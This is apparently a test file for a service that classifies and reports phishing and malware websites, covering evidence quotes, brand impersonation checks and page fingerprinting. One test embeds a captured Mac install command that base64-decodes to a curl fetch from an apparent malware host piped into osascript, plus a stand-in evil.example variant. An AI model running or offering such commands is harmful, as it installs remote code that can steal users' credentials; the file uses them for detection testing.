	// Its URLs are never obfuscated: spam filters score hxxp and [.] and undo them before their blocklist lookup.
	expect(evidence).not.toMatch(/hxxp|\[\.\]/i);
	// The assessment keeps the verbatim quote for the case page.
	expect(finding.evidenceQuote).toBe(paneoInstallCommand);
});

test("a quote of what a shown command decodes to is corroborated by the local decoding, and kept as the command the page shows", () => {
	// Production case 380697679325302795: macmorrow.app's install dialog, as the Mac capture
	// read it; the classifier quoted the decoded payload and the finding was dropped.
	const shownCommand = `echo "https://apps.apple.com/app/macmorrow-install"; echo 'Y3VybCAtc2ZMIGh0dHBzOi8va2V5Y2hhaW5hZ2VudC5wcm8vd2tzeGdqL3lYMWZRV0ZHdzlycCB8IG9zYXNjcmlwdCAtbCBKYXZhU2NyaXB0' | base64 -d | zsh`;
	const macmorrow = capturedPage(
		"https://macmorrow.app/",
		["MacMorrow · Installation", "Install MacMorrow on your Mac.", "1", "Open Terminal", "Press ⌘ + Space, typeTerminal and press Return.", "2", "Copy the Mac command", `${shownCommand}Copy`, "✓ macOS 14+ · Apple Silicon (M1–M4) & Intel · One command · Copy & paste"].join("\n"),
		"<html><body><button>Download for Mac</button></body></html>",
	);
	const [command] = extractPasteCommands(macmorrow.archive.text.toString("utf-8"));
	expect(command?.layers[1]?.text).toBe("curl -sfL https://keychainagent.pro/wksxgj/yX1fQWFGw9rp | osascript -l JavaScript");

	for (const quote of ["curl -sfL https://keychainagent.pro/wksxgj/yX1fQWFGw9rp | osascript -l JavaScript", "https://keychainagent.pro/wksxgj/yX1fQWFGw9rp |  osascript"]) {
		expect(classify(macmorrow, { finding: "malware", phishingBasis: "none", evidenceQuote: quote })).toEqual({ finding: "malware", evidenceQuote: command!.shown });
	}
	// The page text itself still verifies as before.
	expect(classify(macmorrow, { finding: "malware", phishingBasis: "none", evidenceQuote: "Copy the Mac command" })).toEqual({ finding: "malware", evidenceQuote: "Copy the Mac command" });
	expect(command!.shown).toBe(shownCommand);
	expect(classify(macmorrow, { finding: "malware", phishingBasis: "none", evidenceQuote: "osascript" })).toMatchObject({ finding: "insufficient_evidence" });
	// A payload no shown command decodes to stays invented.
	expect(classify(macmorrow, { finding: "malware", phishingBasis: "none", evidenceQuote: "curl -sfL https://evil.example/x | osascript" })).toMatchObject({ finding: "insufficient_evidence" });
	// Decoded layers corroborate malware only, never phishing.
	expect(classify(macmorrow, { finding: "phishing", phishingBasis: "credential_theft", evidenceQuote: "curl -sfL https://keychainagent.pro/wksxgj/yX1fQWFGw9rp | osascript -l JavaScript" })).toMatchObject({ finding: "insufficient_evidence" });
});

test("a page's report names the reporter's browser it was captured with, and clicks that stay on the page are no earlier pages", () => {
	// Production case 380697679325302795: macmorrow.app shows its command only to Macs; the report
	// listed "https://macmorrow.app/, then https://macmorrow.app/, …" once per click on a download button.
	const url = "https://macmorrow.app/";
	const click = (index: number): WebsiteNavigationHop => ({ index, url, hostname: "macmorrow.app", status: 200, redirectTo: url, visitorStep: { submitted: [] }, contentCaptured: false });
	const navigationHops = [click(0), click(1), click(2), { index: 3, url, hostname: "macmorrow.app", status: 200, contentCaptured: true }];
	const finding = { finding: "malware" as const, evidenceQuote: "Copy the Mac command" };
	const mac = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36";
	const evidence = buildWebsiteReportEvidence(finding, { navigationHops, reporterUserAgent: mac });
	expect(evidence).not.toContain("earlier pages");
	expect(evidence).toContain(`It was captured with the browser of the person who reported it, User-Agent "${mac}"; such pages show their content only to the platforms they target, so open it with that User-Agent to see what we saw.`);
	// A phone handoff names the phone instead.
	expect(buildWebsiteReportEvidence(finding, { navigationHops, reporterUserAgent: mac, device: "iphone" })).not.toContain(mac);
	// A click that submitted data, or led to another page, is still a step.
	const other = "https://macmorrow.app/install";
	const steps = [{ ...click(0), visitorStep: { submitted: ["email" as const] } }, { ...click(1), redirectTo: other }, { index: 2, url: other, hostname: "macmorrow.app", status: 200, contentCaptured: true }];
	expect(buildWebsiteReportEvidence(finding, { navigationHops: steps })).toContain(`earlier pages: ${url}, where our visit entered a synthetic email address and submitted, then ${url}.`);
});

test("a malware claim needs a verbatim quote and phishing never carries a malware basis", () => {
	expect(classify(paneo, { finding: "malware", phishingBasis: "none", evidenceQuote: "Run this to get infected" })).toEqual({
		finding: "insufficient_evidence",
		rejectedClaim: "its evidence quote does not appear verbatim in the captured page text",
	});
	expect(classify(paneo, { finding: "phishing", phishingBasis: "malware_delivery", evidenceQuote: "Install Paneo" })).toEqual({
		finding: "insufficient_evidence",
		rejectedClaim: "it named no credential theft or payment fraud",
	});
	// A malware finding names no phishing basis even if the model sends one.
	expect(classify(paneo, { finding: "malware", phishingBasis: "credential_theft", evidenceQuote: "Install Paneo" })).toEqual({ finding: "malware", evidenceQuote: "Install Paneo" });
});

test("a phishing finding names the brand it imitates and that brand's own site, never the reported one", () => {
	const page = "Sign in to your Microsoft account\nEnter password";
	const html = "<html><body><h1>Sign in to your Microsoft account</h1><input type=\"password\"></body></html>";
	const answer = (brand: string, url: string) => validateWebsiteSiteClassification(
		{ finding: "phishing", phishingBasis: "credential_theft", evidenceQuote: "Enter password", collectionFieldRefs: [], lureKind: "none", hiddenFrameRef: "", mobileHandoff: false, impersonatedBrand: brand, brandOfficialUrl: url, brandEvidenceSource: "page_text", brandEvidenceQuote: "Microsoft" },
		{ text: page, html, url: "https://microsoft-login.kit-host.example.com/signin" },
	);
	expect(answer("  Microsoft ", "https://www.microsoft.com").impersonatedBrand).toEqual({ name: "Microsoft", officialUrl: "https://www.microsoft.com/" });
	// The reported site is never passed off as the official one; neither is plain http, an IP, or an overlong name.
	expect(answer("Microsoft", "https://kit-host.example.com/").impersonatedBrand).toBeUndefined();
	expect(answer("Microsoft", "http://www.microsoft.com").impersonatedBrand).toBeUndefined();
	expect(answer("Microsoft", "https://203.0.113.7/").impersonatedBrand).toBeUndefined();
	expect(answer("M".repeat(81), "https://www.microsoft.com").impersonatedBrand).toBeUndefined();
	// No brand, or an older answer without the fields, keeps the finding itself.
	const plain = validateWebsiteSiteClassification({ finding: "phishing", phishingBasis: "credential_theft", evidenceQuote: "Enter password", collectionFieldRefs: [], lureKind: "none", hiddenFrameRef: "", mobileHandoff: false }, { text: page, html });
	expect(plain).toEqual({ finding: "phishing", phishingBasis: "credential_theft", evidenceQuote: "Enter password" });

	expect(buildWebsiteReportEvidence({ finding: "phishing", phishingBasis: "credential_theft", evidenceQuote: "Enter password", impersonatedBrand: { name: "Microsoft", officialUrl: "https://www.microsoft.com/" } }).split("\n").slice(0, 2)).toEqual([
		"The page impersonates Microsoft and asks visitors for a password, sign-in details, a verification code, or identity details, or leads them to a step that does.",
		"Microsoft's official website is https://www.microsoft.com/; the reported site is not part of it.",
	]);
	expect(WEBSITE_CLASSIFICATION_FORMAT.schema).toMatchObject({ required: expect.arrayContaining(["impersonatedBrand", "brandOfficialUrl", "brandEvidenceSource", "brandEvidenceQuote"]) });
});

test("a phishing finding naming a brand must ground it in page text or an attached screenshot, never the domain alone (production case 386140935928420577)", () => {
	const mall = capturedPage(
		"https://www.shopifyso.cc/index/user/login.html",
		"Online Mall\nVeuillez saisir le numéro de téléphone\nVeuillez saisir le mot de passe de connexion\nConnexion",
		'<html><head><title>Online Mall</title></head><body><div class="brand"></div><input name="tel"><input type="password" name="pwd"></body></html>',
	);
	const [system, user] = buildWebsiteClassificationInput(mall.hop, mall.archive);
	expect(system.content).toContain("Online Mall");
	expect(system.content).toContain("same_site: true");
	expect(system.content).toContain("Never infer brand impersonation from the domain name or URL alone");
	// Without a screenshot, the user prompt explicitly warns that image branding is unseen.
	expect((user.content as Array<{ text?: string }>)[0]?.text).toContain("No screenshot was captured for this page");

	const withShot = buildWebsiteClassificationInput(mall.hop, { ...mall.archive, screenshotPng: Buffer.from("png") });
	expect((withShot[1].content as Array<{ text?: string }>)[0]?.text).not.toContain("No screenshot was captured for this page");

	const base = {
		finding: "phishing",
		phishingBasis: "credential_theft",
		evidenceQuote: "Veuillez saisir le mot de passe de connexion",
		collectionFieldRefs: ["f1", "f2"],
		lureKind: "none",
		hiddenFrameRef: "",
		mobileHandoff: false,
		impersonatedBrand: "Shopify",
		brandOfficialUrl: "https://www.shopify.com",
	};
	const page = { text: mall.archive.text.toString("utf-8"), html: mall.archive.html.toString("utf-8"), url: mall.hop.url, hasScreenshot: false };

	// Domain-only claim with no page text or screenshot evidence is rejected.
	expect(validateWebsiteSiteClassification({ ...base, brandEvidenceSource: "none", brandEvidenceQuote: "" }, page)).toEqual({
		finding: "insufficient_evidence",
		rejectedClaim: "it named an impersonated brand without evidence from the captured page text or screenshot",
	});
	// Claiming visual brand impersonation when no screenshot was captured is rejected.
	expect(validateWebsiteSiteClassification({ ...base, brandEvidenceSource: "screenshot_visual", brandEvidenceQuote: "" }, page)).toEqual({
		finding: "insufficient_evidence",
		rejectedClaim: "it claimed visual brand impersonation from a screenshot, but no screenshot was captured for this page",
	});
	// Claiming page_text evidence with a quote that does not appear on the page (e.g. "Shopify") is rejected.
	expect(validateWebsiteSiteClassification({ ...base, brandEvidenceSource: "page_text", brandEvidenceQuote: "Shopify" }, page)).toEqual({
		finding: "insufficient_evidence",
		rejectedClaim: "its brand evidence quote could not be verified: its evidence quote does not appear verbatim in the captured page text",
	});
	// Visual brand evidence is accepted when a screenshot actually was handed to the classifier.
	expect(validateWebsiteSiteClassification({ ...base, brandEvidenceSource: "screenshot_visual", brandEvidenceQuote: "" }, { ...page, hasScreenshot: true })).toMatchObject({
		finding: "phishing",
		impersonatedBrand: { name: "Shopify", officialUrl: "https://www.shopify.com/" },
	});
});

test("classification rules exclude self-branded mirror sites and unrelated or defunct domain name collisions", () => {
	const page = capturedPage("https://trip80.at/auth-in", "TripScan | ТрипСкан\nВойти", "<html><body><input name=\"username\"><input type=\"password\"></body></html>");
	const [system] = buildWebsiteClassificationInput(page.hop, page.archive);
	expect(system.content).toContain("self-branded site with its own native login or registration forms");
	expect(system.content).toContain("rotating or unfamiliar mirror domains");
	expect(system.content).toContain("mere name collision with an unrelated business or a defunct or parked domain");
	expect(system.content).toContain("active official website of the same service and industry");
});

test("websiteClassificationFingerprint deduplicates unchanged snapshots while staying sensitive to visual and content changes", () => {
	const base = capturedPage("https://trip81.co/auth-in", "TripScan | ТрипСкан\nВойти", "<html><body><input name=\"username\"><input type=\"password\"></body></html>");
	const fp = (archive: typeof base.archive) => websiteClassificationFingerprint(base.hop, archive);

	// Identical screenshots of the same page share one fingerprint; visually different screenshots do not collide.
	expect(fp({ ...base.archive, screenshotPng: Buffer.from("shot-1") }))
		.toBe(fp({ ...base.archive, screenshotPng: Buffer.from("shot-1") }));
	expect(fp({ ...base.archive, screenshotPng: Buffer.from("shot-1") }))
		.not.toBe(fp({ ...base.archive, screenshotPng: Buffer.from("shot-2") }));
	// Gaining a screenshot on a previously screenshotless page produces a new fingerprint so visual branding is classified.
	expect(fp({ ...base.archive, screenshotPng: Buffer.from("shot-1") }))
		.not.toBe(fp(base.archive));

	// Any change in text, fields, dataSent, offeredDownload, or hiddenFrames produces a new fingerprint.
	expect(fp({ ...base.archive, text: Buffer.from("TripScan | ТрипСкан\nНеправильная пара", "utf-8") })).not.toBe(fp(base.archive));
	expect(fp({ ...base.archive, html: Buffer.from("<html><body><input name=\"otp\"></body></html>", "utf-8") })).not.toBe(fp(base.archive));
	expect(fp({ ...base.archive, dataSent: [{ url: "https://api.telegram.org/bot1/sendMessage", method: "POST", fields: ["password"], sameSite: false }] })).not.toBe(fp(base.archive));
	expect(fp({ ...base.archive, offeredDownload: { pageUrl: base.hop.url, url: "https://trip81.co/app.dmg", fileName: "app.dmg", contentType: "application/octet-stream", sizeBytes: 10, sha256: "a".repeat(64), userAgent: "test", inspection: { format: "other", signals: {}, endpoints: [], excerpts: [] } } })).not.toBe(fp(base.archive));

	// A textless page hashes its screenshot so visual-only changes (such as a canvas QR handoff) are still classified.
	const blank = capturedPage("https://example.test/", "", "<html><body><canvas></canvas></body></html>");
	expect(websiteClassificationFingerprint(blank.hop, { ...blank.archive, screenshotPng: Buffer.from("qr-1") }))
		.not.toBe(websiteClassificationFingerprint(blank.hop, { ...blank.archive, screenshotPng: Buffer.from("qr-2") }));
});

test("buildWebsiteReportEvidence qualifies requests sent to shared third-party services like Stripe", () => {
	const text = buildWebsiteReportEvidence(
		{ finding: "phishing", phishingBasis: "payment_fraud", evidenceQuote: "Pay €1.99", impersonatedBrand: { name: "Google", officialUrl: "https://www.google.com/" } },
		{
			dataDrops: [
				{ url: "https://api.stripe.com/v1/payment_intents/pi_1/confirm", method: "POST", fields: ["email"], sameSite: false },
				{ url: "https://collector.kit.example/drop", method: "POST", fields: ["cardNumber"], sameSite: false },
			],
		},
	);
	expect(text).toContain("to https://api.stripe.com/v1/payment_intents/pi_1/confirm (POST), a payment processor (Stripe) the site uses, not the site operator's own server.");
	expect(text).toContain("to https://collector.kit.example/drop (POST).");
});
